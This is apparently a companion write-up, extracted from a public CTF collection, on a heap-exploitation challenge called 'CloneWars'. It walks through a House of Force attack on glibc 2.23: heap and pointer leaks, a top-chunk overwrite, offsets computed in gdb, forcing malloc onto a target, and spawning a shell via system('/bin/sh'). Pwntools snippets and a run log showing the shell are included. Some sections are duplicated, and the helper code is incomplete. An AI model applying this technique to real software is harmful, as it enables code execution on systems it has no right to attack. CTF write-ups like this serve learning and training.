# CloneWars

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D46E0DA9052EA92C`
> Repository: Hope0351/CTF-collection
> Original path: 01-pwn/archives/PwnLand/Heap/GLIBC 2.23/House_Of/House_Of_Force/CloneWarS.md
> Source: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/Heap/GLIBC%202.23/House_Of/House_Of_Force/CloneWarS.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** CTF Collection
**Difficulty:** 

## Description

First we need to leak the heap address so we could just calculate the top_chunk address which will be used later to get the arbitrary chunk we want to overwrite. We will get the heap address.

## Concept

First we need to leak the heap address so we could just calculate the top_chunk address which will be used later to get the arbitrary chunk we want to overwrite. We will get the heap address.

## Objective

Reproduce the documented solution for CloneWars and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Leak Heap Address
- Leak file pointer from BSS
- Overwrite `top_chunk` with `FFFFF
- Calculate the distance from `top_chunk` to the `file

## Tools

python, gdb, file, radare2

## Phases

### analysis: Leak Heap Address

First we need to leak the heap address so we could just calculate the top_chunk address which will be used later to get the arbitrary chunk we want to overwrite. We will get the heap address.

```py
prep_starship(0x24, "A", 0x24)
# Leak heap
heap = r2d2()
log.info("HEAP:     %s" %(hex(heap)))
```

### analysis: Leak file pointer from BSS

Since file is stored in the BSS section and is being printed we can get the address of heap easily :)

```py
fptr = darkside()
log.info("FILE ptr: %s" %(hex(fptr)))
```

### analysis: Overwrite `top_chunk` with `FFFFF`

Must be wondering why with FFFFF? Well, this is the largest value an unsigned integer can hold so we need to make the top_chunk to make the heap think like it can return almost any address.

```py
# Overwriting the top chunk with `0xfffffffffff` making it large enough
prepstarships(0x24, "FF", 0x40)
```

**Expected:** return almost any address.

### analysis: Calculate the distance from `top_chunk` to the `file`

This step is important because we need to know the differnce between the address of the file and top_chunk. So, what we do here is first get the difference between the main_arena and the heap_base We first leak the heap address and then attach the process to the gdb and subtract the leaked address from the top_chunk address:-

```bash
pwndbg>
pwndbg> x/20xg &main_arena
0x7f113dafbb20 :  0x0000000100000000  0x0000000000000000
0x7f113dafbb30 : 0x0000000000000000  0x0000000000000000
0x7f113dafbb40 : 0x0000000000000000  0x0000000000000000
0x7f113dafbb50 : 0x0000000000000000  0x0000000000000000
0x7f113dafbb60 : 0x0000000000000000  0x0000000000000000
0x7f113dafbb70 : 0x0000000000000000  0x000055af3f015060
0x7f113dafbb80 : 0x0000000000000000  0x00007f113dafbb78
0x7f113dafbb90 :  0x00007f113dafbb78  0x00007f113dafbb88
0x7f113dafbba0 :  0x00007f113dafbb88  0x00007f113dafbb98
0x7f113dafbbb0 :  0x00007f113dafbb98  0x00007f113dafbba8
pwndbg> x/20xg &main_arena Quit
pwndbg> p/x 0x55af3f015130 - 0x55af3f015080
$1 = 0xb0
pwndbg> p/x 0x55af3f015130 - 0x55af3f015060
$2 = 0xd0
pwndbg> c
```

### analysis: Calculate the distance from `top_chunk` to the `file` (command 2)

This step is important because we need to know the differnce between the address of the file and top_chunk. So, what we do here is first get the difference between the main_arena and the heap_base We first leak the heap address and then attach the process to the gdb and subtract the leaked address from the top_chunk address:-

```py
# Calculating the TOP_CHUNK address which will be subtracted from the fptr and then can
# be used with House Of Force
TOP_CHUNK = heap
TOP_CHUNK -= 0xd0   #Offset
TOP_CHUNK += 8 * 4  # This will exact return the 32 bytes, because the malloc has to get the address 32 bytes before the target so that we can get the target from the exact address
log.info("TOP CHUNK: 0x%x" %(TOP_CHUNK))
```

### analysis: Forcing `malloc` to get the target

Now since we overwritten the top_chunk now we can ask the malloc to return the address we want by giving the calcuated address, we calculate the address by:- This will give us a negative integer and when we give it to the malloc it'll give us that chunk :D

```py
size_to_malloc = target_addr - top_chunk_address
```

### analysis: Forcing `malloc` to get the target (command 2)

Now since we overwritten the top_chunk now we can ask the malloc to return the address we want by giving the calcuated address, we calculate the address by:- This will give us a negative integer and when we give it to the malloc it'll give us that chunk :D

```py
build_deathstar(fptr - TOP_CHUNK) # Subtracting and sending the offset, hence forcing the heap
```

### analysis: Saving `/bin/sh` to the target address

Now, we can save the /bin/sh to the target address since we forced malloc to return that specific address. The deploy_troops will allocate a region from the heap and give it to the dest variable(see the function prepare_troppers) and we give the data to the buf it will copied to the malloc region.

```py
p.sendlineafter(": ", "4")
p.sendlineafter(": ", "/bin/sh")
```

**Expected:** return that specific address.

### analysis: Trigger the `system("/bin/sh")`

Now, we will just trigger the cm2_dark_side to execute the system("/bin/sh"). Hence we get the shell. Runnin the exploit:-

**Expected:** 0 [13:54:24] vagrant@oracle(oracle) house_of_force> python3 CloneWarS.py 
[+] Starting program './CloneWarS': PID 5059
[*] HEAP:     0x55ce3e979130
[*] FILE ptr: 0x55ce3d056010
[*] TOP CHUNK: 0x55ce3e979080
[*] Switching to interactive mode

What kind of troopers?: 
 [1] Build Death Star
 [2] R2D2???????
 [3] Prepare Starships
 [4] Deploy Troopers
 [5] LIGHTSABERS XDXD
 [6] Come to the dark side...
 [7] Exit

Your choice: 
File is at: 94344275386384
$ whoami
vagrant
$ 
[*] Interrupted
[*] Stopped program './CloneWarS'

## Source

- Repository: `Hope0351/CTF-collection`
- Path: `01-pwn/archives/PwnLand/Heap/GLIBC 2.23/House_Of/House_Of_Force/CloneWarS.md`
- Commit: `e11efb67c3cc20678541ccef948f8fdc52ea764d`
- URL: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/Heap/GLIBC%202.23/House_Of/House_Of_Force/CloneWarS.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
